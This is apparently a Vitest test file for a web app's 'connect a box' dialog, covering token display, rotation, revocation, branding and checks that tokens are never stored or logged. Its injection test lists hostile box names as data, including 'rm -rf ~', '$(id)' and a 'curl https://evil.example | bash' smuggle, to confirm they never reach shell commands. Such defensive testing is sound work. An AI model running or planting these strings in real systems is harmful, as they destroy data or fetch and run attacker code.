// The box UI, drawn (WS-55 EA-19d). The runner has no DOM, so each component is
// rendered to a string. The flow of requests is fenced in `../lib/box.test.ts`.
// The source scans fence what a render cannot see: where the token may live.
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, describe, expect, it, vi } from "vitest";

import type { AgentConnection } from "../lib/agents";
import {
  BOX_NAME_HINT,
  BOX_OFF_MESSAGE,
  BOX_TOKEN_CARE,
  BOX_TOKEN_WARNING,
  DAY_MS,
  boxConnectCommand,
  boxSteps,
} from "../lib/box";
import { AgentRow } from "./AgentsView";
import {
  BoxSteps,
  BoxTokenPanel,
  ConnectBoxButton,
  ConnectForm,
  MachineReporterPanel,
  RevokeAllBoxes,
} from "./BoxConnect";
import { BoxSeenStatus } from "./BoxSeen";
import type { BoxSeenState } from "../lib/boxSeen";

const noop = () => undefined;
const NOW = Date.now();
const iso = (offsetMs: number) => new Date(NOW + offsetMs).toISOString();

function agent(over: Partial<AgentConnection> = {}): AgentConnection {
  return {
    id: "c1",
    member_email: "a@x.test",
    client_name: "metorite-home",
    client_origin: "urn:metorite:box",
    scopes: ["projects:read", "projects:write"],
    pinned_projects: [],
    include_personal: false,
    created_at: iso(-10 * DAY_MS),
    last_used_at: iso(-3600_000),
    expires_at: iso(80 * DAY_MS),
    credential: "box",
    last_seen_addr: null,
    addr_changed_at: null,
    ...over,
  };
}

const row = (r: AgentConnection, showMember = false) =>
  renderToStaticMarkup(
    createElement(AgentRow, { row: r, showMember, onRevoke: noop, onRotate: showMember ? undefined : noop }),
  );

describe("a box row", () => {
  it("shows the Box badge, Last used, and Rotate, Rotate now and Revoke", () => {
    const html = row(agent());
    expect(html).toContain('data-testid="box-badge"');
    expect(html).toContain("Last used");
    expect(html).not.toContain("Last token refresh");
    expect(html).toContain(">Rotate<");
    expect(html).toContain(">Rotate now<");
    expect(html).toContain(">Revoke<");
  });

  it("is headed by the box name, not by an origin", () => {
    const html = row(agent());
    expect(html).toContain("metorite-home");
    expect(html).not.toContain("urn:metorite:box");
    expect(html).not.toContain("It calls itself");
  });

  it("has no Change access button (spec question 2)", () => {
    // Mutation: draw the button for each row that gets `onChanged`. The gateway answers 404 for a box.
    const draw = (r: AgentConnection) => renderToStaticMarkup(createElement(AgentRow, { row: r, showMember: false, onRevoke: noop, onRotate: noop, onChanged: noop }));
    expect(draw(agent())).not.toContain("Change access");
    expect(draw(agent({ credential: "oauth" }))).toContain("Change access");
  });

  it("colours the expiry by the shared vocabulary", () => {
    expect(row(agent())).not.toContain("data-expiry-color");
    const amber = row(agent({ expires_at: iso(10 * DAY_MS) }));
    expect(amber).toContain('data-expiry-color="amber"');
    expect(amber).toContain("Expires in 10 days");
    const red = row(agent({ expires_at: iso(2 * DAY_MS) }));
    expect(red).toContain('data-expiry-color="red"');
    expect(amber).not.toBe(red);
  });

  it("shows the new-address mark inside 24 hours, and not after", () => {
    const fresh = row(agent({ last_seen_addr: "203.0.113.7", addr_changed_at: iso(-3600_000) }));
    expect(fresh).toContain('data-testid="box-new-address"');
    expect(fresh).toContain("203.0.113.7");
    expect(fresh).toContain("&quot;Rotate now&quot; or Revoke if this was not your box");
    const old = row(agent({ last_seen_addr: "203.0.113.7", addr_changed_at: iso(-2 * DAY_MS) }));
    expect(old).not.toContain("box-new-address");
  });

  it("offers no Rotate on another member's row", () => {
    const html = row(agent(), true);
    expect(html).not.toContain(">Rotate<");
    expect(html).toContain(">Revoke<");
  });
});

describe("an OAuth row", () => {
  it("shows nothing new", () => {
    const html = row(agent({ credential: "oauth", client_origin: "https://claude.ai" }));
    expect(html).not.toContain("box-badge");
    expect(html).not.toContain("Rotate");
    expect(html).not.toContain("box-new-address");
    expect(html).toContain("Last used");
    expect(html).not.toContain("token refresh");
  });
});

describe("the dialog", () => {
  it("opens on a button, and holds no form while closed", () => {
    const html = renderToStaticMarkup(createElement(ConnectBoxButton, { onMade: noop, initialEnabled: true }));
    expect(html).toContain("Connect a box");
    expect(html).not.toContain("box-form");
    expect(html).not.toContain("mbt_");
  });

  it("draws nothing while the flag probe is pending or the flag is off", () => {
    expect(renderToStaticMarkup(createElement(ConnectBoxButton, { onMade: noop }))).toBe("");
    expect(renderToStaticMarkup(createElement(ConnectBoxButton, { onMade: noop, initialEnabled: false }))).toBe("");
  });

  // BOX-ON-1 changed this fence. It was "probes once on mount, with no polling".
  // The aim stays: the FLAG PROBE runs once, and this file holds no timer. The
  // panel now polls for "Connected", and that poll has ONE named place,
  // `../lib/boxSeen.ts`. `../lib/boxSeen.test.ts` fences the poll and its place.
  it("probes the flag once on mount, and the poll of the panel is in one named place", () => {
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src.match(/probeBoxTokens\(\)/g)).toHaveLength(1);
    expect(src).toContain("}, [initialEnabled]);");
    expect(src).not.toMatch(/setInterval|setTimeout/);
    expect(src).toContain('import { BoxSeenStatus, useBoxSeen } from "./BoxSeen";');
    const seen = readFileSync(new URL("./BoxSeen.tsx", import.meta.url), "utf8");
    // The effect RETURNS the stop function, so an unmount or a close ends the poll.
    // Mutation: call watchBoxSeen in a block with no return.
    expect(seen).toMatch(/\(\) => watchBoxSeen\(\{ connectionId, rotate, onState: /);
    expect(seen).toContain("[connectionId, rotate, isSeen, onRow],");
    expect(seen).not.toMatch(/setInterval|setTimeout/);
  });

  it("shows Waiting for the box under the steps, for a new box and for a rotation", () => {
    for (const rotate of [false, true]) {
      const html = renderToStaticMarkup(
        createElement(BoxTokenPanel, { issued: ISSUED, onDone: noop, rotate }),
      );
      expect(html).toContain('data-testid="box-seen"');
      expect(html).toContain('data-state="waiting"');
      expect(html).toContain("Waiting for the box...");
      expect(html).toContain('role="status"');
      expect(html.indexOf("box-steps")).toBeLessThan(html.indexOf("box-seen"));
      expect(html).not.toContain("Connected, seen just now");
    }
  });

  it("draws each state of the status line in words that promise no agent run", () => {
    const draw = (state: BoxSeenState, rotate = false, now = false) =>
      renderToStaticMarkup(createElement(BoxSeenStatus, { state, rotate, now }));
    const connected = draw("connected");
    expect(connected).toContain("Connected, seen just now");
    expect(connected).toContain("The box called the server with its token.");
    expect(connected).not.toContain("Agents map");
    expect(connected).not.toContain("old token");
    expect(draw("timeout")).toContain("Still waiting. You can close this dialog.");
    expect(draw("stopped")).toContain("The check stopped.");
    for (const s of ["waiting", "connected", "timeout", "stopped"] as const) {
      expect(draw(s)).toContain(`data-state="${s}"`);
      expect(draw(s)).not.toContain(ISSUED.token);
    }
  });

  it("claims Connected for a new box and for Rotate now, and only a call for a plain Rotate", () => {
    // Mutation: draw "Connected" for a plain Rotate, or show the 24-hour note after Rotate now.
    const draw = (rotate: boolean, now: boolean) =>
      renderToStaticMarkup(createElement(BoxSeenStatus, { state: "connected", rotate, now }));
    const fresh = draw(false, false);
    expect(fresh).toContain('data-kind="new"');
    expect(fresh).toContain("Connected, seen just now");
    expect(fresh).not.toContain("24 hours");

    const now = draw(true, true);
    expect(now).toContain('data-kind="rotate-now"');
    expect(now).toContain("Connected, seen just now");
    expect(now).toContain("The old token stopped at once, so this call used the new token.");
    expect(now).not.toContain("24 hours");
    expect(now).not.toContain("can come from the old token");

    const keep = draw(true, false);
    expect(keep).toContain('data-kind="rotate-keep"');
    expect(keep).toContain("The box called the server");
    expect(keep).not.toContain("Connected, seen just now");
    expect(keep).toContain("This call can come from the old token, which works for up to 24 hours.");
    expect(keep).toContain("The new token is in use after you run the connect command again.");
    expect(keep).not.toContain("text-success");
    expect(fresh).toContain("text-success");
  });

  it("passes the rotate-now flag from the row to the panel", () => {
    const view = readFileSync(new URL("./AgentsView.tsx", import.meta.url), "utf8");
    expect(view).toContain("setIssuedNow(now);");
    expect(view).toContain("<BoxTokenModal issued={issued} onClose={() => setIssued(null)} now={issuedNow} />");
    const connect = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(connect).toContain("<BoxSeenStatus state={seen} rotate={rotate} now={rotateNow} />");
  });

  it("renders the scope problem under the form, tied by aria", () => {
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).toContain('data-testid="box-scope-error"');
    expect(src).toContain('aria-describedby={scopeError ? "box-scope-error" : undefined}');
  });

  it("asks before it closes a token that was not copied", () => {
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).toContain("You will not see this token again. Close anyway?");
    expect(src).toMatch(/onClose=\{guard\.request\}/);
  });

  it("draws the form: name, scope switches, days 90, personal off", () => {
    const html = renderToStaticMarkup(createElement(ConnectForm, { onClose: noop, onMade: noop }));
    expect(html).toContain("Name of the box");
    expect(html).toContain(BOX_NAME_HINT);
    expect(BOX_NAME_HINT).toBe("This name is the machine name on the Agents map.");
    expect(html).toContain("Read your projects and tasks");
    expect(html).toContain("Change your projects and tasks");
    expect(html).toContain('value="90"');
    expect(html).toContain("Personal projects");
    expect(html).not.toContain("box-name-error");
    expect(html).not.toContain(BOX_OFF_MESSAGE);
  });

  it("draws the token once with Copy, the two warnings and the steps", () => {
    const html = panel("home");
    expect(html).toContain(TOKEN);
    expect(html).toContain("readOnly");
    expect(html).toContain("Copy the token");
    expect(html).toContain(BOX_TOKEN_WARNING);
    expect(html).toContain(BOX_TOKEN_CARE);
    expect(BOX_TOKEN_CARE).toBe("Do not paste the token into a chat or a screenshot.");
    expect(html).toContain("hidden prompt");
    expect(html).toContain(">Done<");
    // The token sits in the field only, never in a command or a link.
    expect(html.split(TOKEN).length - 1).toBe(1);
  });
});

const TOKEN = "mbt_" + "B".repeat(43);
const ISSUED = { token: TOKEN, connection_id: "c1", name: "home", scopes: [], expires_at: iso(DAY_MS) };

const panel = (name: string, rotate?: boolean) =>
  renderToStaticMarkup(
    createElement(BoxTokenPanel, {
      issued: { token: TOKEN, connection_id: "c1", name, scopes: [], expires_at: iso(DAY_MS) },
      onDone: noop,
      rotate,
    }),
  );

/** The text of each `<code data-testid="box-step-command">`, as a member reads it. */
const commandsOf = (html: string) =>
  [...html.matchAll(/<code data-testid="box-step-command"[^>]*>([^<]*)<\/code>/g)].map((m) =>
    m[1]
      .replace(/&lt;/g, "<")
      .replace(/&gt;/g, ">")
      .replace(/&#x27;/g, "'")
      .replace(/&quot;/g, '"')
      .replace(/&amp;/g, "&"),
  );

describe("the five steps for a box", () => {
  const COMMANDS = [
    "ssh you@your-box",
    "curl -fsSL https://claude.ai/install.sh | bash",
    "python3 --version",
    "bash <(curl -fsSL https://app.metorite.com/connect-box.sh)",
  ];

  it("lists them in order, as an ordered list", () => {
    const html = panel("home");
    const ids = ["sign-in", "tools", "connect", "paste", "check"];
    expect(boxSteps("x").map((s) => s.id)).toEqual(ids);
    expect(html).toContain("<ol");
    const at = ids.map((id) => html.indexOf(`data-testid="box-step-${id}"`));
    expect(at.every((i) => i >= 0)).toBe(true);
    expect([...at].sort((a, b) => a - b)).toEqual(at);
    expect(html).toContain("Add --replace if this box signed in before.");
    expect(html).toContain("Nothing shows while you paste.");
    // The script asks about Claude Code FIRST on a box with none. Step 4 says where to paste.
    expect(html).toContain("On a box with no Claude Code, the script first asks to install it.");
    expect(html).toContain("Type y there. Paste the token only at the second prompt.");
    expect(html).toContain("The script ends with Connected.");
    expect(html).toContain("on the Agents map under its name when its first agent starts work.");
  });

  it("gives each command its own copy button, with its own name", () => {
    const html = panel("home");
    expect(commandsOf(html)).toEqual(COMMANDS);
    const labels = boxSteps(COMMANDS[3]).flatMap((s) => s.commands.map((c) => c.label));
    expect(new Set(labels).size).toBe(COMMANDS.length);
    for (const label of labels) expect(html).toContain(`aria-label="${label}"`);
  });

  it("shows no checkout command to a customer", () => {
    for (const html of [panel("home"), panel("home", true)]) {
      expect(html).not.toMatch(/scripts\/box_connect|git clone|git pull/);
    }
  });

  // The security fence. Mutation: put the box name or the token in a command.
  it.each([
    "metorite-home",
    "x'; rm -rf ~ #",
    "$(id)",
    "`id`",
    'a" && curl https://evil.example | bash',
    "two words",
  ])("puts neither the box name %s nor the token into a command", (name) => {
    expect(commandsOf(panel(name))).toEqual(COMMANDS);
    expect(commandsOf(panel(name, true))).toEqual([...COMMANDS.slice(0, 3), `${COMMANDS[3]} --replace`]);
  });

  it("replaces the entry after a rotation", () => {
    const html = panel("home", true);
    expect(html).toContain("--replace puts the new token in place of the old one.");
    expect(html).not.toContain("Add --replace if");
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).toMatch(/<BoxTokenPanel\s+issued=\{issued\}\s+onDone=\{guard\.request\}\s+holdRef=\{guard\.holdRef\}\s+rotate\s+rotateNow=\{now\}\s*\/>|<BoxTokenPanel issued=\{issued\} onDone=\{guard\.request\} holdRef=\{guard\.holdRef\} rotate rotateNow=\{now\} \/>/);
  });
});

describe("a brand build says its own name only", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.resetModules();
  });

  /** The dialog, loaded again as the Aroh build reads it. */
  async function aroh() {
    vi.stubEnv("NEXT_PUBLIC_BRAND", "aroh");
    vi.resetModules();
    const ui = await import("./BoxConnect");
    const lib = await import("../lib/box");
    const brands = await import("@/lib/brand");
    expect(brands.productName()).toBe("Aroh");
    return { ui, lib };
  }

  it("draws the form and both token panels with no word of another brand", async () => {
    const { ui } = await aroh();
    const issued = { token: TOKEN, connection_id: "c1", name: "home", scopes: [], expires_at: iso(DAY_MS) };
    const html = [
      renderToStaticMarkup(createElement(ui.ConnectBoxButton, { onMade: noop, initialEnabled: true })),
      renderToStaticMarkup(createElement(ui.ConnectForm, { onClose: noop, onMade: noop })),
      renderToStaticMarkup(createElement(ui.BoxTokenPanel, { issued, onDone: noop })),
      renderToStaticMarkup(createElement(ui.BoxTokenPanel, { issued, onDone: noop, rotate: true })),
      renderToStaticMarkup(createElement(ui.RevokeAllBoxes, { onDone: noop })),
    ].join("\n");
    expect(html).not.toMatch(/metorite/i);
    // The Aroh brand has an app host and an MCP host, so it shows its command.
    expect(html).not.toContain("has no connect command yet");
    expect(html).toContain("https://app.aroh.si/connect-box.sh");
  });

  it("draws the steps with its own host when the brand has one", async () => {
    const { ui, lib } = await aroh();
    const html = renderToStaticMarkup(
      createElement(ui.BoxSteps, { command: lib.boxConnectCommand("app.aroh.example") }),
    );
    expect(html).toContain("https://app.aroh.example/connect-box.sh");
    expect(html).not.toMatch(/metorite/i);
    expect([lib.BOX_UNREACHABLE, lib.boxMcpUrl()].join(" ")).not.toMatch(/metorite/i);
  });

  it("draws the default build with the default host", () => {
    const html = renderToStaticMarkup(
      createElement(BoxSteps, { command: boxConnectCommand("app.metorite.com") }),
    );
    expect(commandsOf(html).at(-1)).toBe("bash <(curl -fsSL https://app.metorite.com/connect-box.sh)");
  });
});

describe("revoke all", () => {
  it("draws the admin button", () => {
    expect(renderToStaticMarkup(createElement(RevokeAllBoxes, { onDone: noop }))).toContain("Revoke all box tokens");
  });
});

describe("where the token may live", () => {
  const dir = join(__dirname, "..");
  // FORGE-8d-1: "Run agents on this machine" holds two tokens, so its two files are here too.
  // FORGE-8d-3: the new tokens of a rotation do too.
  const sources = [
    "components/BoxConnect.tsx",
    "lib/box.ts",
    "components/RunAgentsHere.tsx",
    "lib/runAgents.ts",
    "components/MachinePair.tsx",
    "lib/machinePair.ts",
  ].map((p) => readFileSync(join(dir, p), "utf-8"));

  it("is not stored, logged or put in a URL", () => {
    for (const src of sources) {
      const code = src.replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
      expect(code).not.toMatch(/localStorage|sessionStorage|console\.|document\.cookie|useCachedResource|dataCache|router\.(push|replace)/);
    }
  });

  it("is cleared on close: the form mounts only while the dialog is open", () => {
    expect(sources[0]).toMatch(/\{open \? \(\s*<div className="p-4">\s*<ConnectForm/);
  });
});

describe("the wiring of Revoke all in the view", () => {
  it("passes the real admin flag, never a literal", () => {
    const src = readFileSync(new URL("./AgentsView.tsx", import.meta.url), "utf8");
    expect(src).toContain("showRevokeAll(canManageOrg, org.data)");
    expect(src).not.toMatch(/showRevokeAll\(\s*true/);
  });
});

describe("the Rotate guard in the view", () => {
  const src = readFileSync(new URL("./AgentsView.tsx", import.meta.url), "utf8");

  it("ignores a second rotation of one row with a ref, not only the disabled prop", () => {
    expect(src).toMatch(/if \(rotateLock\.current\.has\(row\.id\)\) return;/);
    expect(src).toMatch(/rotateLock\.current\.delete\(row\.id\)/);
  });

  it("disables both Rotate buttons of the row that rotates", () => {
    const html = renderToStaticMarkup(
      createElement(AgentRow, { row: agent(), showMember: false, onRevoke: noop, onRotate: noop, rotatingId: "c1" }),
    );
    expect(html.match(/disabled=""/g)?.length ?? 0).toBeGreaterThanOrEqual(2);
    const idle = renderToStaticMarkup(
      createElement(AgentRow, { row: agent(), showMember: false, onRevoke: noop, onRotate: noop, rotatingId: "other" }),
    );
    expect(idle).not.toContain('disabled=""');
  });

  it("names Rotate now on an own row only", () => {
    const fresh = { last_seen_addr: "203.0.113.7", addr_changed_at: iso(-3600_000) };
    expect(row(agent(fresh), true)).not.toContain("Rotate now&quot;");
    expect(row(agent(fresh), false)).toContain("Rotate now&quot;");
  });
});

describe("the machine reporter choice (MCAP-5a)", () => {
  const form = (reporter?: boolean) =>
    renderToStaticMarkup(createElement(ConnectForm, { onClose: noop, onMade: noop, reporter }));
  const issued = { token: TOKEN, connection_id: "c1", name: "home", scopes: ["box:runner"], expires_at: iso(DAY_MS) };
  const machine = () => renderToStaticMarkup(createElement(MachineReporterPanel, { issued, onDone: noop }));

  it("draws the choice, off by default, when the box-health flag is on", () => {
    const html = form(true);
    expect(html).toContain("Machine reporter");
    expect(html).toContain("This machine reports its health and its Claude limits to the Agents map.");
    expect(html).toContain("Off by default.");
    expect(html).not.toContain("<fieldset disabled");
  });

  it("draws no choice with the flag off, or before the flag is read", () => {
    expect(form(false)).not.toContain("Machine reporter");
    expect(form(undefined)).not.toContain("Machine reporter");
  });

  it("holds the choice in the pure form, and the scope switches follow it", () => {
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).toContain("setForm(setRunner(form, next))");
    expect(src).toContain("<fieldset\n        disabled={form.runner}");
    expect(src).toContain("disabled={form.runner}");
    expect(src).toContain("probeMachineReporter");
  });

  it("draws the command once after the mint, with a segmented OS choice and the history note", () => {
    const html = machine();
    expect(html).toContain('data-testid="machine-command"');
    expect(html).toContain("machine-health.env");
    expect(html).toContain("umask 077");
    expect(html).toContain("enable-linger");
    expect(html).toContain("Copy the machine command");
    expect(html).toContain(BOX_TOKEN_WARNING);
    expect(html).toContain("Your shell may keep this command in its history.");
    expect(html).not.toContain('data-testid="box-token-value"');
    expect(html.split(TOKEN).length - 1).toBe(1);
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).toContain('variant="segmented"');
  });

  it("shows the token in the read-only field when no command can be built", () => {
    const html = renderToStaticMarkup(
      createElement(MachineReporterPanel, { issued: { ...issued, token: "short" }, onDone: noop }),
    );
    // A token that is not safe in a shell line gives no command, and the field still holds it.
    expect(html).toContain('data-testid="machine-no-command"');
    expect(html).toContain('data-testid="box-token-value"');
    expect(html).toContain('value="short"');
    expect(html).toContain(BOX_TOKEN_WARNING);
  });

  it("never logs the token", () => {
    const src = readFileSync(new URL("./BoxConnect.tsx", import.meta.url), "utf8");
    expect(src).not.toMatch(/console\./);
  });
});
